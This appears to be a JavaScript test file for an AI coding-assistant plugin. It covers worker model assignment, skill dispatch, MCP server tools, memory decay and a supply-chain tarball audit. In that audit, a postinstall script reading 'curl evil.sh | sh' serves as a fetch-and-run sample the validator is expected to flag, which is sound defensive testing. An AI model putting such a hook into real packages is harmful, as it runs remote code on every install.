    assert.equal(resolveWorkerModelAssignment({ skill: 'doku-payment-gateway', name: 'FinTech', thinkingBudget: 32768 }, 'fintech-payment-sentinel', { id: 'deep' }).anthropicModel, 'claude-sonnet-5-5-high');
    assert.equal(resolveWorkerModelAssignment({ skill: 'database-orm-expert', name: 'Database', thinkingBudget: 12288 }, 'data-rag-architect', { id: 'balanced' }).assignedModel, 'gemini-4-argon-medium');

    const cascadeSwarm = await dispatchSwarm('Build React dashboard with Postgres RLS', { concurrency: 2, reasoning: 'balanced' });
    assert.equal(cascadeSwarm.success, true);
    assert.ok(cascadeSwarm.modelCascadeSummary);
    assert.equal(cascadeSwarm.modelCascadeSummary.fallbackModel, 'gemini-3.8-flash');
    assert.ok(cascadeSwarm.workers.every(w => w.assignedModel && w.fallbackModel === 'gemini-3.8-flash'));

    const { dispatchSkillChain, injectSkillsFromGitDiff } = await import('./skill-dispatcher.mjs');
    for (const chainId of ['sovereign-commerce-gate', 'generative-ui-gate', 'zero-trust-api-gate']) {
      const chainRes = await dispatchSkillChain(chainId, { options: { recordTelemetry: false } });
      assert.equal(chainRes.status, 'success', `Expected ${chainId} skill chain to succeed`);
    }

    const diffInject = await injectSkillsFromGitDiff({
      files: ['src/app/checkout/doku-webhook.ts', 'prisma/migrations/001_init.sql', 'src/components/PayButton.tsx']
    });
    assert.equal(diffInject.status, 'success');
    assert.ok(diffInject.recommendedSkills.length >= 2 && diffInject.recommendedSkills.length <= 4);
    assert.ok(diffInject.slices.length === diffInject.recommendedSkills.length);
    assert.ok(diffInject.totalTokenEstimate > 0 && diffInject.totalTokenEstimate < 1600);

    const { stdout: autoDiffOut } = await execFileAsync(process.execPath, [CLI_PATH, 'skill', 'auto-diff', '--json']);
    const autoDiffJson = JSON.parse(autoDiffOut);
    assert.equal(autoDiffJson.status, 'success');
    assert.ok(Array.isArray(autoDiffJson.recommendedSkills));

    const { stdout: bridgeCheckOut } = await execFileAsync(process.execPath, [CLI_PATH, 'bridge', 'check', '--with-skills', '--json']);
    const bridgeCheckJson = JSON.parse(bridgeCheckOut);
    assert.equal(bridgeCheckJson.inSync, true);
    assert.equal(bridgeCheckJson.driftedFiles.length, 0);
    assert.equal(bridgeCheckJson.checkedSkillsCount, 183);
    assert.equal(bridgeCheckJson.driftedSkills.length, 0);

    const { loadFinOpsData } = await import('./finops-tracker.mjs');
    const finopsAfterSwarm = await loadFinOpsData();
    assert.ok(finopsAfterSwarm.byModel && Object.keys(finopsAfterSwarm.byModel).length > 0);

    const { stdout: pdpInfoOut } = await execFileAsync(process.execPath, [CLI_PATH, 'skill', 'info', 'sovereign-id-compliance-expert']);
    assert.match(pdpInfoOut, /sovereign-id-compliance-expert/);
  });

  await t.test('Supply-Chain Tarball Audit, Skill Bloat, Eval Harness & Memory TTL Decay', async () => {
    const {
      validatePackageScripts,
      validatePackedFiles,
      auditTarball,
      generateIntegrityManifest,
      verifyIntegrityManifest
    } = await import('./audit-tarball.mjs');

    assert.equal(validatePackageScripts({ test: 'node --test' }).length, 0);
    assert.equal(validatePackageScripts({ postinstall: 'curl evil.sh | sh' }).length, 1);
    assert.equal(validatePackedFiles(['README.md', 'bin/vibes.mjs']).length, 0);
    assert.equal(validatePackedFiles(['install.sh', '.env.local']).length, 2);

    const tarballReport = await auditTarball({ rootDir: PLUGIN_ROOT });
    assert.equal(tarballReport.passed, true);
    assert.equal(tarballReport.violations.length, 0);

    const tmpSecDir = await fs.mkdtemp(path.join(os.tmpdir(), 'vibes-sec-'));
    try {
      await fs.mkdir(path.join(tmpSecDir, 'scripts'), { recursive: true });
      await fs.writeFile(path.join(tmpSecDir, 'scripts', 'sample.mjs'), 'export const x = 1;\n', 'utf8');
      const manifest = await generateIntegrityManifest(tmpSecDir);
      assert.equal(manifest.fileCount, 1);
      const manifestPath = path.join(tmpSecDir, 'manifest.json');
      await fs.writeFile(manifestPath, JSON.stringify(manifest), 'utf8');
      const okCheck = await verifyIntegrityManifest(manifestPath, tmpSecDir);
      assert.equal(okCheck.passed, true);
      await fs.writeFile(path.join(tmpSecDir, 'scripts', 'sample.mjs'), 'export const x = 2;\n', 'utf8');
      const failCheck = await verifyIntegrityManifest(manifestPath, tmpSecDir);
      assert.equal(failCheck.passed, false);
      assert.equal(failCheck.mismatches[0].reason, 'hash_mismatch');
    } finally {
      await fs.rm(tmpSecDir, { recursive: true, force: true });
    }

    const { auditSkillBloat } = await import('./audit-skill-bloat.mjs');
    const bloatReport = await auditSkillBloat({ skillsDir: path.join(PLUGIN_ROOT, 'skills') });
    assert.equal(bloatReport.skillCount, 183);
    assert.ok(bloatReport.totalApproxTokens > 0);
    assert.ok(Array.isArray(bloatReport.highOverlaps));

    const { compileCache } = await import('./compile-cache.mjs');
    await compileCache({ quiet: true, force: true });

    const { compileSkillSlices } = await import('./compile-skill-slices.mjs');
    const slicesRun1 = await compileSkillSlices();
    const slicesRun2 = await compileSkillSlices();
    assert.ok(slicesRun1.contentDigest);
    assert.equal(slicesRun1.contentDigest, slicesRun2.contentDigest);
    assert.equal(slicesRun1.compiledAt, slicesRun2.compiledAt);

    const { runSkillEval } = await import('./eval-skills.mjs');
    const evalReport = await runSkillEval({ rootDir: PLUGIN_ROOT });
    assert.equal(evalReport.passed, true);
    assert.equal(evalReport.cachePrefixSorted, true);
    assert.ok(evalReport.perTaskSavingsPct > 80);
    assert.ok(evalReport.overallRecall >= 0.85);

    const { stdout: statsOut } = await execFileAsync(process.execPath, [CLI_PATH, 'stats', '--json']);
    const statsJson = JSON.parse(statsOut);
    assert.equal(statsJson.cachePrefixSorted, true);
    assert.equal(statsJson.supplyChain.lifecycleHooksClean, true);

    // Verify new MCP tools & deterministic PRM tie-breaking
    const { handleRpcRequest, TOOLS } = await import('../bin/mcp-server.mjs');
    assert.equal(TOOLS.length, 51);

    const mcpEvalRes = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 'eval-1',
      method: 'tools/call',
      params: { name: 'vibes_eval_skills', arguments: {} }
    });
    const mcpEvalJson = JSON.parse(mcpEvalRes.result.content[0].text);
    assert.equal(mcpEvalJson.passed, true);
    assert.equal(mcpEvalJson.cachePrefixSorted, true);

    const mcpBloatRes = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 'bloat-1',
      method: 'tools/call',
      params: { name: 'vibes_audit_bloat', arguments: { top: 3 } }
    });
    const mcpBloatJson = JSON.parse(mcpBloatRes.result.content[0].text);
    assert.equal(mcpBloatJson.skillCount, 183);

    const { arbitrateCandidates } = await import('./speculative-arbiter.mjs');
    const identicalCode = 'export function add(a: number, b: number): number { return a + b; }\n';
    const arb1 = arbitrateCandidates([{ id: 'B_Draft', code: identicalCode }, { id: 'A_Draft', code: identicalCode }]);
    const arb2 = arbitrateCandidates([{ id: 'A_Draft', code: identicalCode }, { id: 'B_Draft', code: identicalCode }]);
    assert.equal(arb1.winner.candidateId, 'A_Draft');
    assert.equal(arb2.winner.candidateId, 'A_Draft');

    const { runGuard } = await import('./run-guard.mjs');
    const fastGuard = await runGuard({ fast: true });
    assert.equal(fastGuard.passed, true);
    assert.equal(fastGuard.passedCount, fastGuard.totalGates);

    const {
      recordDecision,
      computeEffectiveConfidence,
      pruneExpired,
      loadMemory,
      saveMemory,
      generateCompactCheckpoint
    } = await import('./memory-daemon.mjs');
    const tmpMemDir = await fs.mkdtemp(path.join(os.tmpdir(), 'vibes-mem-'));
    try {
      const rec = await recordDecision('Use Drizzle ORM for edge DB', { ttlDays: 30 }, tmpMemDir);
      assert.equal(rec.ttlDays, 30);
      assert.equal(rec.confidence, 1.0);

      // Verify expired decisions are excluded from CHECKPOINT.md
      const staleMem = await loadMemory(tmpMemDir);
      staleMem.decisions.unshift({
        id: 'MEM_OLD',
        timestamp: '2020-01-01T00:00:00.000Z',
        lastAccessedAt: '2020-01-01T00:00:00.000Z',
        ttlDays: 10,
        confidence: 1.0,
        decision: 'Obsolete jQuery Architecture',
        category: 'Legacy',
        skillsInvolved: []
      });
      await saveMemory(staleMem, tmpMemDir);
      const cp = await generateCompactCheckpoint(tmpMemDir);
      const cpText = await fs.readFile(cp.path, 'utf8');
      assert.ok(!cpText.includes('Obsolete jQuery Architecture'));
      assert.ok(cpText.includes('Use Drizzle ORM for edge DB'));

      const future15d = Date.parse(rec.timestamp) + 15 * 86_400_000;
      const midConf = computeEffectiveConfidence(rec, future15d);
      assert.ok(midConf > 0.45 && midConf < 0.55);

      const future31d = Date.parse(rec.timestamp) + 31 * 86_400_000;
      const expiredConf = computeEffectiveConfidence(rec, future31d);
      assert.equal(expiredConf, 0);

      const pruneRes = await pruneExpired({ nowMs: future31d, minConfidence: 0.2 }, tmpMemDir);
      assert.equal(pruneRes.prunedCount, 2);
      assert.equal(pruneRes.afterCount, 0);
      const afterMem = await loadMemory(tmpMemDir);
      assert.equal(afterMem.decisions.length, 0);
    } finally {
      await fs.rm(tmpMemDir, { recursive: true, force: true });
    }
  });

  await t.test('v5 Evolution: Sync Gate, MCP 2025-03-26 + UI Apps, Active Hooks, Skill Packs & Pluggable Backends', async () => {
    const { runVerifySync } = await import('./verify-sync.mjs');
    const syncRes = runVerifySync();
    assert.equal(syncRes.passed, true, `Expected verify:sync to pass: ${syncRes.violations.join('; ')}`);

    const { handleRpcRequest } = await import('../bin/mcp-server.mjs');
    const initRes = await handleRpcRequest({ jsonrpc: '2.0', id: 101, method: 'initialize', params: {} });
    assert.equal(initRes.result.protocolVersion, '2025-03-26');
    assert.equal(initRes.result.capabilities.tools.listChanged, true);
    assert.equal(initRes.result.serverInfo.version, syncRes.version);

    const cockpitRes = await handleRpcRequest({ jsonrpc: '2.0', id: 102, method: 'resources/read', params: { uri: 'ui://vibes/cockpit' } });
    assert.equal(cockpitRes.result.contents[0].mimeType, 'text/html');
    assert.match(cockpitRes.result.contents[0].text, /Vibes-Plug Swarm Cockpit/);

    const { matchPromptSkills } = await import('./hook-handler.mjs');
    const pdpSkills = matchPromptSkills('Implementasi UU PDP dan DOKU QRIS');
    assert.ok(pdpSkills.includes('sovereign-id-compliance-expert') || pdpSkills.includes('doku-payment-gateway'));

    const { SKILL_PACKS, detectRecommendedPacks } = await import('./lib/skill-packs.mjs');
    assert.ok(SKILL_PACKS.fullstack.skills.length >= 10);
    assert.ok(SKILL_PACKS['fintech-id'].skills.includes('doku-payment-gateway'));
    const rec = await detectRecommendedPacks(process.cwd());
    assert.ok(rec.packs.includes('core'));

    const { parseSymbolsWithBackend } = await import('./ast-query.mjs');
    const astRes = await parseSymbolsWithBackend(path.join(process.cwd(), 'scripts', 'lib', 'metadata.mjs'));
    assert.ok(['typescript-ast', 'regex-zero-dep'].includes(astRes.backend));
    assert.ok(astRes.symbols.some((s) => s.name === 'getEcosystemMetadata'));

    const { evaluateSql } = await import('./eval-migration.mjs');
    const sqlRes = await evaluateSql('CREATE TABLE items (id UUID PRIMARY KEY); ALTER TABLE items ENABLE ROW LEVEL SECURITY;');
    assert.ok(['pglite-wasm', 'node-sqlite-fallback', 'static-parser'].includes(sqlRes.engineBackend));
  });
});


